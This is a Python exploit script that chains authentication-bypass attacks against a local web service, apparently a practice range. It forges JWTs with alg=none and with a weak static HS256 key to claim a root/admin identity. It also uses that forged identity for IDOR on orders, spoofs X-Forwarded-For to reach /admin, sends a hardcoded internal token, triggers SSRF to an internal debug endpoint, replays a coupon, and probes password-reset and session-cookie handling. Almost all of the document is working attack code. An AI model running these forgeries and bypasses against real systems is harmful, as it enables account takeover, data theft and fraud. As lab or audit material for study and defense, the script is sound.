#!/usr/bin/env python3
"""Aggregate end-to-end verification: auth bypass without any legit credential."""
import base64, hmac, hashlib, json, http.client, time

BASE = ("127.0.0.1", 8890)

def b64u(b):
    return base64.urlsafe_b64encode(b).decode().rstrip("=")

def req(method, path, body=None, headers=None, tag=""):
    c = http.client.HTTPConnection(*BASE, timeout=5)
    h = dict(headers or {})
    raw = None
    if body is not None:
        raw = json.dumps(body)
        h["Content-Type"] = "application/json"
        h["Content-Length"] = str(len(raw))
    c.request(method, path, body=raw, headers=h)
    r = c.getresponse()
    data = r.read(4096).decode("utf-8", "replace")
    print(f"--- [{tag}] {method} {path}  headers={h}")
    print(f"    >>> HTTP {r.status} {r.reason}  Set-Cookie={r.getheader('Set-Cookie')!r}")
    print("    " + data.replace("\n", "\n    "))
    c.close()
    return r.status, data

def hs256(payload, secret=b"range-demo-secret-do-not-reuse", sig_secret=None):
    hdr = {"alg": "HS256", "typ": "JWT"}
    hs = b64u(json.dumps(hdr, separators=(",", ":")).encode())
    ps = b64u(json.dumps(payload, separators=(",", ":")).encode())
    sig = b64u(hmac.new(sig_secret or secret, f"{hs}.{ps}".encode(), hashlib.sha256).digest())
    return f"{hs}.{ps}.{sig}"

def alg_none(payload):
    hdr = {"alg": "none", "typ": "JWT"}
    hs = b64u(json.dumps(hdr, separators=(",", ":")).encode())
    ps = b64u(json.dumps(payload, separators=(",", ":")).encode())
    return f"{hs}.{ps}."

print("=== 0. runtime level ===")
req("GET", "/health", tag="health")

print("\n=== 1. baseline: anonymous access to login-only resource ===")
req("GET", "/api/user/profile", tag="anon-profile")
req("GET", "/api/orders/3", tag="anon-order3")

print("\n=== 2. JWT forgery: alg=none (should be blocked at L2) ===")
t_none = alg_none({"sub": "root", "role": "admin", "tenant": "t0"})
req("GET", "/api/user/profile", headers={"Authorization": "Bearer " + t_none}, tag="alg-none")

print("\n=== 3. JWT forgery: HS256 with public static weak key, arbitrary new identity ===")
t_weak = hs256({"sub": "root", "role": "admin", "tenant": "t0"})
req("GET", "/api/user/profile", headers={"Authorization": "Bearer " + t_weak}, tag="weakkey-root")
print("    forged token =", t_weak)

print("\n=== 4. IDOR with the forged identity (order 3 belongs to root) ===")
req("GET", "/api/orders/3", headers={"Authorization": "Bearer " + t_weak}, tag="order3-forged")
req("GET", "/api/orders/2", headers={"Authorization": "Bearer " + t_weak}, tag="order2-forged")

print("\n=== 5. /admin: no credential -> 403; forged X-Forwarded-For:127.0.0.1 -> 200 ===")
req("GET", "/admin", tag="admin-anon")
req("GET", "/admin", headers={"X-Forwarded-For": "127.0.0.1"}, tag="admin-xff")

print("\n=== 6. internal debug endpoint with hardcoded static token ===")
req("GET", "/api/internal/debug", tag="debug-anon")
req("GET", "/api/internal/debug", headers={"X-Internal-Token": "internal-service-token-7f2a"}, tag="debug-token")

print("\n=== 7. SSRF: server-side fetch of internal-only endpoint (token auto-attached) ===")
req("GET", "/api/fetch?url=http%3A%2F%2F127.0.0.1%3A8890%2Fapi%2Finternal%2Fdebug",
    headers={"Authorization": "Bearer " + t_weak}, tag="ssrf-internal")

print("\n=== 8. coupon replay with forged identity ===")
for i in (1, 2):
    req("POST", "/api/coupon/redeem", body={"code": "WELCOME50"},
        headers={"Authorization": "Bearer " + t_weak}, tag=f"coupon-{i}")

print("\n=== 9. password-reset / session-fixation surface probes ===")
for p in ["/api/forgot", "/api/reset", "/api/password/reset"]:
    req("GET", p, tag="reset-get")
for p in ["/api/forgot", "/api/reset", "/api/password/reset"]:
    req("POST", p, body={"email": "root@local"}, tag="reset-post")
print("\n(see login Set-Cookie above: none -> no server-side session id to fix)")
req("POST", "/api/login", body={"username": "alice", "password": "alice123"}, tag="login-cookie-check")
print("\n=== 10. does the server accept a client-supplied session cookie/header? ===")
req("GET", "/api/user/profile", headers={"Cookie": "session=root; PHPSESSID=root; JSESSIONID=root"}, tag="cookie-only")
